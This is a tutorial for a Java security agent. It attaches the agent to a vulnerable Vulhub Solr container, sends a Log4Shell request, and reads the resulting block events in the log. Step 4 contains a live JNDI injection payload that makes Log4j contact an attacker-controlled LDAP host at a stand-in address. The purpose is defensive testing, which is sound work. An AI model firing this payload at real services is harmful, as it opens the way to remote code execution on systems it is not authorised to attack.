# Block Log4Shell without a build

This tutorial attaches the released agent JAR to a Solr container that has a vulnerable Log4j. The vulnerability is Log4Shell, CVE-2021-44228. You send a Log4Shell request. Then you read the block event in the container log. You need Docker, `curl`, and a POSIX shell.

1. Download the agent JAR from the latest release.

```bash
curl -fsSLO https://github.com/xuing/oh-my-rasp/releases/latest/download/ohmyrasp-agent-all.jar
```

The file `ohmyrasp-agent-all.jar` is now in the current directory.

2. Start Solr from the [Vulhub](https://github.com/vulhub/vulhub) image with the agent attached.

```bash
docker run -d --name ohmyrasp-solr -p 8983:8983 \
	-v "$PWD/ohmyrasp-agent-all.jar:/opt/ohmyrasp/ohmyrasp-agent-all.jar:ro" \
	-e SOLR_OPTS="-javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar -Dohmyrasp.standalone=true" \
	vulhub/solr:8.11.0
```

Docker prints the container ID. `-Dohmyrasp.standalone=true` selects [standalone mode](agent.md#operating-modes), which blocks and writes events to `stderr`.

3. Wait until Solr answers.

```bash
until curl -sf -o /dev/null "http://localhost:8983/solr/admin/info/system"; do sleep 2; done
```

The command prints nothing. It returns when Solr is ready, after about half a minute.

4. Send the Log4Shell request. The request tells Log4j to look up a name on an LDAP server that the attacker chooses.

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G "http://localhost:8983/solr/admin/cores" \
	--data-urlencode 'action=${jndi:ldap://attacker.example:1389/Exploit}'
```

`curl` prints `400`. Solr rejects the unknown action with or without the agent, so the status does not show the block.

5. Read the block events in the container log.

```bash
docker logs ohmyrasp-solr 2>&1 | grep ohmyrasp-detection
```

You see more than one line like this line, because Log4j resolves the name more than once for one request.

```json
{"event":"ohmyrasp-detection","timestamp":1796465024417,"hook":"InitialContext.lookup","algorithm":"java8_jndi_remote_lookup","action":"block","confidence":92,"message":"Remote JNDI lookup reached a Java 8 naming sink","details":{"lookup":"ldap://attacker.example:1389/Exploit","decision_basis":"url_scheme_selection"}}
```

6. Remove the container.

```bash
docker rm -f ohmyrasp-solr
```

Docker prints `ohmyrasp-solr`.

To see Log4j connect out from a container that has no agent, run [`java-agent/acceptance/vulhub/log4j/solr-java8.sh`](../java-agent/acceptance/vulhub/log4j/solr-java8.sh). The script sends the request to that container and records the connection on a listener.
